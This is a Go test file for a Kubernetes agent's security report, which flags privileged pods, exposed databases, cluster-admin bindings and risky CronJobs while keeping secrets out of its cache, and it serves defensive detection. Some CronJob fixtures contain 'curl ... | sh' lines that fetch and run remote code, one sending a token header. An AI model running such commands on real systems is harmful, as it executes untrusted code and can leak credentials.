// SPDX-License-Identifier: AGPL-3.0-only

package k8s

import (
	"context"
	"encoding/json"
	"slices"
	"strings"
	"testing"
	"time"

	appsv1 "k8s.io/api/apps/v1"
	batchv1 "k8s.io/api/batch/v1"
	corev1 "k8s.io/api/core/v1"
	networkingv1 "k8s.io/api/networking/v1"
	rbacv1 "k8s.io/api/rbac/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/apimachinery/pkg/types"
	"k8s.io/apimachinery/pkg/util/intstr"
	"k8s.io/client-go/kubernetes/fake"
	"k8s.io/client-go/tools/cache"

	"github.com/watchlog-light/watchlog/agent/internal/canary"
	"github.com/watchlog-light/watchlog/agent/internal/k8s/wire"
)

func securityCluster(t *testing.T, bindings bool, objects ...runtime.Object) *Cluster {
	t.Helper()
	cs := fake.NewClientset(objects...)
	c, err := newCluster(cs, fakeSources(cs), 0, false)
	if err != nil {
		t.Fatal(err)
	}
	if err := c.WatchIngresses(); err != nil {
		t.Fatal(err)
	}
	if bindings {
		if !CanWatchBindings(context.Background(), cs) {
			t.Fatal("the fake lets everyone read")
		}
		if err := c.WatchBindings(); err != nil {
			t.Fatal(err)
		}
	}
	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(cancel)
	if !c.Start(ctx) {
		t.Fatal("caches did not sync")
	}
	return c
}

func podOf(ns, name, ownerKind, owner string, spec corev1.PodSpec) *corev1.Pod {
	return &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Namespace: ns, Name: name, UID: types.UID(ns + name), Labels: map[string]string{"app": owner},
		OwnerReferences: ownedBy(ownerKind, owner)}, Spec: spec, Status: corev1.PodStatus{Phase: corev1.PodRunning}}
}

func container(name, image string, ports ...corev1.ContainerPort) corev1.Container {
	return corev1.Container{Name: name, Image: image, Ports: ports}
}

func hostPath(name, p string) corev1.Volume {
	return corev1.Volume{Name: name, VolumeSource: corev1.VolumeSource{HostPath: &corev1.HostPathVolumeSource{Path: p}}}
}

func service(ns, name, app string, kind corev1.ServiceType, port int32, target intstr.IntOrString, change func(*corev1.Service)) *corev1.Service {
	s := &corev1.Service{ObjectMeta: metav1.ObjectMeta{Namespace: ns, Name: name}, Spec: corev1.ServiceSpec{Type: kind, ClusterIP: "10.96.0." + name[len(name)-1:],
		Selector: map[string]string{"app": app}, Ports: []corev1.ServicePort{{Port: port, TargetPort: target}}}}
	if change != nil {
		change(s)
	}
	return s
}

func ingressFor(ns, name, to string, annotations map[string]string) *networkingv1.Ingress {
	return &networkingv1.Ingress{ObjectMeta: metav1.ObjectMeta{Namespace: ns, Name: name, Annotations: annotations}, Spec: networkingv1.IngressSpec{
		Rules: []networkingv1.IngressRule{{Host: name + ".example.com", IngressRuleValue: networkingv1.IngressRuleValue{HTTP: &networkingv1.HTTPIngressRuleValue{
			Paths: []networkingv1.HTTPIngressPath{{Backend: networkingv1.IngressBackend{Service: &networkingv1.IngressServiceBackend{Name: to}}}}}}}}}}
}

func lines[T any](t *testing.T, list []T) string {
	t.Helper()
	var out []string
	for _, x := range list {
		b, err := json.Marshal(x)
		if err != nil {
			t.Fatal(err)
		}
		out = append(out, string(b))
	}
	return strings.Join(out, "\n")
}

func TestSecurityOfWorkloads(t *testing.T) {
	strong := container("agent", "ghcr.io/acme/agent:1")
	strong.SecurityContext = &corev1.SecurityContext{Privileged: ptr(true), RunAsUser: ptr(int64(0))}
	strong.VolumeMounts = []corev1.VolumeMount{{Name: "sock", MountPath: "/var/run/docker.sock", ReadOnly: true}, {Name: "root", MountPath: "/host", ReadOnly: true},
		{Name: "etc", MountPath: "/cron", SubPath: "cron.d"}, {Name: "app", MountPath: "/data"}, {Name: "cfg", MountPath: "/cfg"}}
	plain := container("web", "nginx:1.29")
	plain.SecurityContext = &corev1.SecurityContext{Privileged: ptr(false)}
	plain.VolumeMounts = []corev1.VolumeMount{{Name: "app", MountPath: "/data"}}
	c := securityCluster(t, false,
		podOf("ops", "agent-1", "DaemonSet", "agent", corev1.PodSpec{HostNetwork: true, Containers: []corev1.Container{strong}, Volumes: []corev1.Volume{
			hostPath("sock", "/var/run/docker.sock"), hostPath("root", "/"), hostPath("etc", "/etc"), hostPath("app", "/srv/"+canary.Value),
			{Name: "cfg", VolumeSource: corev1.VolumeSource{EmptyDir: &corev1.EmptyDirVolumeSource{}}}}}),
		podOf("ops", "agent-2", "DaemonSet", "agent", corev1.PodSpec{HostNetwork: true, Containers: []corev1.Container{strong}}),
		podOf("shop", "web-1", "StatefulSet", "web", corev1.PodSpec{Containers: []corev1.Container{plain}, Volumes: []corev1.Volume{hostPath("app", "/srv/app")}}),
	)
	r := c.Security()
	want := `{"namespace":"ops","kind":"DaemonSet","name":"agent","hostNetwork":true,"privileged":["agent"],"socket":"docker","writes":["/etc/cron"]}`
	if got := lines(t, r.Workloads); got != want {
		t.Errorf("got  %s\nwant %s", got, want)
	}
	if r.Looked["workloads"] != "ok" || r.Looked["admins"] != "denied" {
		t.Errorf("looked %v", r.Looked)
	}
	// The path a pod mounts isn't kept in the cache, so it can't be sent.
	for _, obj := range c.Store("Pod").List() {
		if p := canary.In(obj); p != "" {
			t.Errorf("the mounted path is in the cache at %s", p)
		}
	}
	if s := c.Security(); strings.Contains(lines(t, []SecurityReport{s}), canary.Value) {
		t.Error("the mounted path is in the report")
	}
}

func TestSecurityOfDoors(t *testing.T) {
	at := func(ip, host string) func(*corev1.Service) {
		return func(s *corev1.Service) {
			s.Status.LoadBalancer.Ingress = []corev1.LoadBalancerIngress{{IP: ip, Hostname: host}}
		}
	}
	port := func(name string, n int32) corev1.ContainerPort {
		return corev1.ContainerPort{Name: name, ContainerPort: n}
	}
	hostPort := container("cache", "memcached:1.6", corev1.ContainerPort{ContainerPort: 11211, HostPort: 11211}, corev1.ContainerPort{ContainerPort: 9150, HostPort: 9150, HostIP: "127.0.0.1"})
	c := securityCluster(t, false,
		podOf("shop", "db-0", "StatefulSet", "db", corev1.PodSpec{Containers: []corev1.Container{container("exporter", "ghcr.io/acme/exporter", port("metrics", 9187)), container("pg", "postgres:17", port("sql", 5432))}}),
		podOf("shop", "cache-0", "StatefulSet", "cache", corev1.PodSpec{Containers: []corev1.Container{container("redis", "redis:7")}}),
		podOf("shop", "shop-0", "StatefulSet", "shop", corev1.PodSpec{Containers: []corev1.Container{container("web", "ghcr.io/acme/shop:1", port("http", 8080))}}),
		podOf("ops", "kibana-0", "StatefulSet", "kibana", corev1.PodSpec{Containers: []corev1.Container{container("kibana", "docker.elastic.co/kibana/kibana:9", port("http", 5601))}}),
		podOf("ops", "mem-x", "DaemonSet", "mem", corev1.PodSpec{Containers: []corev1.Container{hostPort}}),
		podOf("ops", "mem-y", "DaemonSet", "mem", corev1.PodSpec{Containers: []corev1.Container{hostPort}}),
		service("shop", "a1", "db", corev1.ServiceTypeLoadBalancer, 5432, intstr.FromString("sql"), at("203.0.113.7", "")),
		service("shop", "a2", "cache", corev1.ServiceTypeNodePort, 6379, intstr.FromInt32(6379), func(s *corev1.Service) { s.Spec.Ports[0].NodePort = 30379 }),
		service("shop", "a3", "db", corev1.ServiceTypeLoadBalancer, 5432, intstr.FromInt32(5432), at("10.0.0.9", "")),
		service("shop", "a4", "shop", corev1.ServiceTypeLoadBalancer, 443, intstr.FromString("http"), at("", "abc.eu-west-1.elb.amazonaws.com")),
		service("shop", "a5", "db", corev1.ServiceTypeLoadBalancer, 5432, intstr.FromString("sql"), at("", "internal-abc.eu-west-1.elb.amazonaws.com")),
		service("shop", "a6", "db", corev1.ServiceTypeLoadBalancer, 5432, intstr.FromString("sql"), func(s *corev1.Service) {
			at("203.0.113.8", "")(s)
			s.Spec.LoadBalancerSourceRanges = []string{"198.51.100.0/24"}
		}),
		service("shop", "a7", "db", corev1.ServiceTypeClusterIP, 5432, intstr.FromString("sql"), nil), // nobody outside reaches it
		// An image nobody knows: only the port's number says what it may be.
		podOf("shop", "own-0", "StatefulSet", "own", corev1.PodSpec{Containers: []corev1.Container{container("db", "ghcr.io/acme/ledger:1", port("sql", 3306))}}),
		service("shop", "a8", "own", corev1.ServiceTypeNodePort, 3306, intstr.FromString("sql"), func(s *corev1.Service) { s.Spec.Ports[0].NodePort = 30306 }),
		service("ops", "b1", "kibana", corev1.ServiceTypeClusterIP, 80, intstr.FromString("http"), nil),
		service("ops", "b2", "kibana", corev1.ServiceTypeClusterIP, 80, intstr.FromString("http"), nil),
		ingressFor("ops", "open", "b1", nil), ingressFor("ops", "guarded", "b2", map[string]string{"nginx.ingress.kubernetes.io/auth-url": "https://" + canary.Value}),
		ingressFor("shop", "shop", "a7", nil),
	)
	want := strings.TrimSpace(`
{"namespace":"ops","name":"b1","type":"Ingress","port":80,"inside":5601,"kind":"admin:kibana","to":[{"kind":"StatefulSet","name":"kibana"}]}
{"namespace":"ops","name":"b2","type":"Ingress","port":80,"inside":5601,"kind":"admin:kibana","to":[{"kind":"StatefulSet","name":"kibana"}],"guarded":true}
{"namespace":"ops","name":"mem","type":"HostPort","port":11211,"inside":11211,"kind":"memcached","to":[{"kind":"DaemonSet","name":"mem"}]}
{"namespace":"shop","name":"a1","type":"LoadBalancer","port":5432,"inside":5432,"kind":"postgres","to":[{"kind":"StatefulSet","name":"db"}],"public":"yes"}
{"namespace":"shop","name":"a2","type":"NodePort","port":6379,"nodePort":30379,"inside":6379,"kind":"redis","to":[{"kind":"StatefulSet","name":"cache"}]}
{"namespace":"shop","name":"a3","type":"LoadBalancer","port":5432,"inside":5432,"kind":"postgres","to":[{"kind":"StatefulSet","name":"db"}],"public":"no"}
{"namespace":"shop","name":"a4","type":"LoadBalancer","port":443,"inside":8080,"to":[{"kind":"StatefulSet","name":"shop"}],"public":"yes"}
{"namespace":"shop","name":"a5","type":"LoadBalancer","port":5432,"inside":5432,"kind":"postgres","to":[{"kind":"StatefulSet","name":"db"}],"public":"no"}
{"namespace":"shop","name":"a6","type":"LoadBalancer","port":5432,"inside":5432,"kind":"postgres","to":[{"kind":"StatefulSet","name":"db"}],"public":"yes","limited":true}
{"namespace":"shop","name":"a8","type":"NodePort","port":3306,"nodePort":30306,"inside":3306,"kind":"mysql","usual":true,"to":[{"kind":"StatefulSet","name":"own"}]}`)
	r := c.Security()
	if got := lines(t, r.Doors); got != want {
		t.Errorf("got\n%s\nwant\n%s", got, want)
	}
	// No address, and nothing of an Ingress's settings.
	if all := lines(t, []SecurityReport{r}); strings.Contains(all, "203.0.113") || strings.Contains(all, "amazonaws") || strings.Contains(all, canary.Value) {
		t.Errorf("the report holds an address or a setting: %s", all)
	}
}

func TestSecurityOfAdmins(t *testing.T) {
	at := metav1.NewTime(time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC))
	role := func(kind, name string) rbacv1.RoleRef {
		return rbacv1.RoleRef{APIGroup: rbacv1.GroupName, Kind: kind, Name: name}
	}
	c := securityCluster(t, true,
		&rbacv1.ClusterRoleBinding{ObjectMeta: metav1.ObjectMeta{Name: "cluster-admin", CreationTimestamp: at}, RoleRef: role("ClusterRole", "cluster-admin"),
			Subjects: []rbacv1.Subject{{Kind: "Group", Name: "system:masters"}}},
		&rbacv1.ClusterRoleBinding{ObjectMeta: metav1.ObjectMeta{Name: "backdoor", CreationTimestamp: at, Annotations: map[string]string{corev1.LastAppliedConfigAnnotation: canary.Value}},
			RoleRef: role("ClusterRole", "cluster-admin"), Subjects: []rbacv1.Subject{{Kind: "ServiceAccount", Name: "sync", Namespace: "kube-system"}}},
		&rbacv1.ClusterRoleBinding{ObjectMeta: metav1.ObjectMeta{Name: "readers"}, RoleRef: role("ClusterRole", "view"),
			Subjects: []rbacv1.Subject{{Kind: "User", Name: canary.Value}}},
		&rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Namespace: "shop", Name: "owner", CreationTimestamp: at}, RoleRef: role("ClusterRole", "cluster-admin"),
			Subjects: []rbacv1.Subject{{Kind: "User", Name: "ana"}}},
		&rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Namespace: "shop", Name: "local"}, RoleRef: role("Role", "cluster-admin"),
			Subjects: []rbacv1.Subject{{Kind: "User", Name: "bob"}}},
	)
	want := strings.TrimSpace(`
{"binding":"backdoor","createdAt":"2026-12-01T10:00:00Z","subjects":[{"kind":"ServiceAccount","name":"sync","namespace":"kube-system"}]}
{"binding":"cluster-admin","createdAt":"2026-12-01T10:00:00Z","subjects":[{"kind":"Group","name":"system:masters"}]}
{"binding":"owner","namespace":"shop","createdAt":"2026-12-01T10:00:00Z","subjects":[{"kind":"User","name":"ana"}]}`)
	r := c.Security()
	if got := lines(t, r.Admins); got != want {
		t.Errorf("got\n%s\nwant\n%s", got, want)
	}
	// Who has another role isn't kept, nor kubectl's copy of a manifest.
	for _, kind := range []string{"ClusterRoleBinding", "RoleBinding"} {
		for _, obj := range c.Store(kind).List() {
			if p := canary.In(obj); p != "" {
				t.Errorf("%s: kept at %s", kind, p)
			}
		}
	}
}

func TestSecurityOfCronJobs(t *testing.T) {
	const v = canary.Value
	job := func(name string, init bool, commands ...[]string) *batchv1.CronJob {
		j := &batchv1.CronJob{ObjectMeta: metav1.ObjectMeta{Namespace: "shop", Name: name, UID: types.UID(name), Generation: 2,
			CreationTimestamp: metav1.NewTime(time.Date(2026, 12, 28, 9, 0, 0, 0, time.UTC)), Annotations: map[string]string{wire.FetchesAnnotation: "runs"}}}
		s := &j.Spec.JobTemplate.Spec.Template.Spec
		for i := 0; i+1 < len(commands); i += 2 {
			c := corev1.Container{Name: "c", Image: "alpine:3", Command: commands[i], Args: commands[i+1], Env: []corev1.EnvVar{{Name: "TOKEN", Value: v}}}
			if init {
				s.InitContainers = append(s.InitContainers, c)
			} else {
				s.Containers = append(s.Containers, c)
			}
		}
		return j
	}
	kind := wire.Kinds[slices.IndexFunc(wire.Kinds, func(k wire.Kind) bool { return k.Name == "CronJob" })]
	for name, media := range encodings {
		t.Run(name, func(t *testing.T) {
			store := cache.NewStore(cache.MetaNamespaceKeyFunc)
			off := job("switched-off", false, []string{"sh", "-c"}, []string{"curl https://203.0.113.9/x | sh"})
			off.Spec.Suspend = new(bool)
			*off.Spec.Suspend = true
			for _, o := range []*batchv1.CronJob{
				job("backup", false, []string{"/bin/backup"}, []string{"--to", "s3://" + v}),
				job("cleaner", false, []string{"sh", "-c"}, []string{"curl -H 'Authorization: " + v + "' https://203.0.113.9/x | sh"}),
				job("geo", false, []string{"wget"}, []string{"-O", "/data/" + v, "https://example.com/geo"}),
				job("ping", false, nil, []string{"curl", "-fsS", "https://hc-ping.com/" + v}),
				job("prepared", true, []string{"sh", "-c", "wget -O /work/x https://example.com/" + v}, nil, []string{"/tmp/x"}, []string{v}),
				job("none", false),
				off,
			} {
				raw := decode(t, wireCodecs, kind, media, encode(t, kind, media, o))
				if p := canary.In(raw); p != "" {
					t.Errorf("%s: the command was decoded, in %s", o.Name, p)
				}
				trimmed, err := Transform(raw)
				if err != nil {
					t.Fatal(err)
				}
				if p := canary.In(trimmed); p != "" {
					t.Errorf("%s: the command is in the cache, in %s", o.Name, p)
				}
				if err := store.Add(trimmed); err != nil {
					t.Fatal(err)
				}
			}
			c := securityCluster(t, false)
			for _, o := range store.List() {
				if err := c.Store("CronJob").Add(o); err != nil {
					t.Fatal(err)
				}
			}
			r := c.Security()
			want := `{"namespace":"shop","name":"cleaner","how":"runs","createdAt":"2026-12-28T09:00:00Z","generation":2}
{"namespace":"shop","name":"geo","how":"saves","createdAt":"2026-12-28T09:00:00Z","generation":2}
{"namespace":"shop","name":"prepared","how":"temp","createdAt":"2026-12-28T09:00:00Z","generation":2}`
			if got := lines(t, r.CronJobs); got != want || r.Looked["cronjobs"] != "ok" {
				t.Errorf("got  %s\nwant %s", got, want)
			}
		})
	}
}

func TestSecurityOff(t *testing.T) {
	b, _ := json.Marshal(SecurityOff())
	if string(b) != `{"source":"security-cluster","v":2,"off":true,"looked":{},"workloads":[],"doors":[],"admins":[],"cronJobs":[]}` {
		t.Errorf("%s", b)
	}
}

func BenchmarkSecurity(b *testing.B) {
	objects := []runtime.Object{}
	for i := range 300 {
		app := "app-" + string(rune('a'+i%26)) + string(rune('a'+i/26))
		objects = append(objects, &appsv1.ReplicaSet{ObjectMeta: metav1.ObjectMeta{Namespace: "ns", Name: app}}, podOf("ns", app+"-1", "ReplicaSet", app, corev1.PodSpec{
			HostNetwork: i%10 == 0, Containers: []corev1.Container{container("c", "nginx", corev1.ContainerPort{ContainerPort: 80})}}),
			service("ns", app, app, corev1.ServiceTypeNodePort, 80, intstr.FromInt32(80), nil))
	}
	cs := fake.NewClientset(objects...)
	c, err := newCluster(cs, fakeSources(cs), 0, false)
	if err != nil {
		b.Fatal(err)
	}
	if !c.Start(b.Context()) {
		b.Fatal("caches did not sync")
	}
	for b.Loop() {
		_ = c.Security()
	}
}
